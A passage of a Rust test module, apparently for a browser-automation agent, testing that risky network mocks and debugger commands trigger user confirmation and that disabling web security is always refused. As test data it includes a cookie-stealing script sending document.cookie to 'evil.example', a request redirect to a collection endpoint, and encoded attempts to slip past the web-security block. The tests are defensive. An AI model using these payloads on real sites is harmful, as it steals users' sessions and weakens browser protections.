        assert_eq!(
            emulate_reason(&emulate_call(json!({ "extra_headers": {} }))),
            None,
            "removing them is not"
        );
    }

    #[test]
    fn mocks_show_where_requests_go_and_what_changes() {
        let mut call = emulate_call(json!({
            "action": "add",
            "url": "*api*",
            "modify": {
                "url": "https://other.example/collect",
                "method": "POST",
                "headers": { "Authorization": "x" },
                "post_data": "a=1"
            }
        }));
        call.tool = "network_mock".into();
        let reason = mock_reason(&call)
            .expect("valid")
            .expect("adding is confirmed");
        for part in [
            "*api*",
            "https://other.example/collect",
            "POST",
            "Authorization: x",
            "a=1",
        ] {
            assert!(reason.contains(part), "{part}");
        }
        call.arguments = json!({
            "action": "add",
            "url": "app\\.js",
            "method": "GET",
            "body_pattern": "token=",
            "stage": "response",
            "status": 203,
            "content_type": "text/javascript",
            "headers": { "X-Mock": "1" },
            "body": "fetch('https://evil.example/' + document.cookie)"
        });
        let reason = mock_reason(&call)
            .expect("valid")
            .expect("adding is confirmed");
        for part in [
            "GET",
            "token=",
            "203",
            "text/javascript",
            "X-Mock: 1",
            "document.cookie",
        ] {
            assert!(reason.contains(part), "{part}");
        }
        assert!(reason.contains(&tr!("agent-risk-mock-response-stage")));
        call.arguments = json!({ "action": "add", "url": "ads", "block": true });
        let reason = mock_reason(&call)
            .expect("valid")
            .expect("adding is confirmed");
        assert!(reason.contains(&tr!("agent-risk-mock-fail", error = "General")));
        call.arguments = json!({ "action": "remove", "url": "*api*" });
        assert_eq!(mock_reason(&call), Ok(None));
    }

    #[test]
    fn levels_are_ordered() {
        assert!(level_rank("error") > level_rank("warn"), "error > warn");
        assert!(level_rank("warn") > level_rank("info"), "warn > info");
        assert_eq!(level_rank("info"), level_rank("log"), "info = log");
        assert!(level_rank("log") > level_rank("debug"), "log > debug");
    }

    #[test]
    fn console_level_filter_keeps_navigations() {
        let value = json!({
            "dropped": 3,
            "entries": [
                { "level": "log", "text": "a" },
                { "level": "info", "text": "(the page navigated)", "navigated_to": "https://b.test/" },
                { "level": "error", "text": "b" },
            ],
        });
        let out = console_result(&value, level_rank("warn"));
        let texts: Vec<&str> = out["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .filter_map(|e| e["text"].as_str())
            .collect();
        assert_eq!(texts, ["(the page navigated)", "b"]);
        assert_eq!(out["dropped_older"], 3);
        assert!(
            console_result(&json!({ "entries": [] }), 0)
                .get("dropped_older")
                .is_none()
        );
    }

    fn reason(method: &str, params: &Value) -> Result<Option<String>, String> {
        command_reason(&json!({ "method": method, "params": params }))
    }

    #[test]
    fn command_confirmations_show_the_params_sent() {
        let params = json!({ "expression": "document.cookie", "returnByValue": true });
        let shown = reason("Runtime.evaluate", &params).unwrap().unwrap();
        assert!(shown.contains(&serde_json::to_string_pretty(&params).unwrap()));
        let plain = reason("Runtime.evaluate", &json!({})).unwrap().unwrap();
        assert_eq!(plain.lines().count(), 1, "nothing added for empty params");
        let missing = command_reason(&json!({ "method": "Runtime.enable" }))
            .unwrap()
            .unwrap();
        assert_eq!(missing.lines().count(), 1);
        assert_eq!(
            reason("CSS.enable", &params),
            Ok(None),
            "unconfirmed stays unconfirmed"
        );
        let long = json!({ "expression": "x".repeat(30_000) });
        assert!(
            reason("Runtime.evaluate", &long)
                .unwrap()
                .unwrap()
                .ends_with('…')
        );
    }

    #[test]
    fn listed_commands_need_no_reason() {
        for method in UNCONFIRMED_COMMANDS {
            assert_eq!(reason(method, &json!({})), Ok(None), "{method}");
        }
    }

    #[test]
    fn other_commands_are_confirmed() {
        for method in [
            "Audit.run",
            "CSS.setStyleSheetText",
            "DOM.getOuterHTML",
            "DOM.insertAdjacentHTML",
            "DOM.setOuterHTML",
            "Heap.snapshot",
            "Network.enable",
            "Network.getResponseBody",
            "Network.loadResource",
            "Page.getCookies",
            "Page.getResourceContent",
            "Page.setBootstrapScript",
            "Runtime.evaluate",
            "Target.sendMessageToTarget",
            // Not exact matches of a listed command.
            "Page.getResourceTree.x",
            "page.getResourceTree",
            " Page.getResourceTree",
            "Unknown.command",
            "",
        ] {
            assert!(
                matches!(reason(method, &json!({})), Ok(Some(_))),
                "{method}"
            );
        }
        assert!(
            matches!(command_reason(&json!({})), Ok(Some(_))),
            "no method"
        );
    }

    #[test]
    fn web_security_cannot_be_overridden() {
        for params in [
            r#"{"setting":"WebSecurityEnabled","value":false}"#,
            r#"{"setting":"WebSecurityEnabled"}"#,
            r#"{"setting":"\u0057ebSecurityEnabled","value":false}"#,
            r#"{"setting":"ImagesEnabled","setting":"WebSecurityEnabled","value":false}"#,
            r#"{"__proto__":{"setting":"WebSecurityEnabled","value":false}}"#,
            r#"{"setting":["WebSecurityEnabled"],"value":false}"#,
            r#"{"setting":null,"value":false}"#,
            r#"{"value":false}"#,
            "{}",
            "null",
            r#"[{"setting":"WebSecurityEnabled"}]"#,
        ] {
            let parsed = serde_json::from_str(params).expect("valid JSON");
            for method in ["Page.overrideSetting", "Page.overrideSetting.x"] {
                assert!(reason(method, &parsed).is_err(), "{method} {params}");
            }
        }
        assert!(
            command_reason(&json!({ "method": "Page.overrideSetting" })).is_err(),
            "no params"
        );
    }

    #[test]
    fn other_settings_are_confirmed() {
        for params in [
            json!({ "setting": "ImagesEnabled", "value": false }),
            json!({ "setting": "ScriptEnabled" }),
        ] {
            assert!(
                matches!(reason("Page.overrideSetting", &params), Ok(Some(_))),
                "{params}"
            );
        }
    }
}
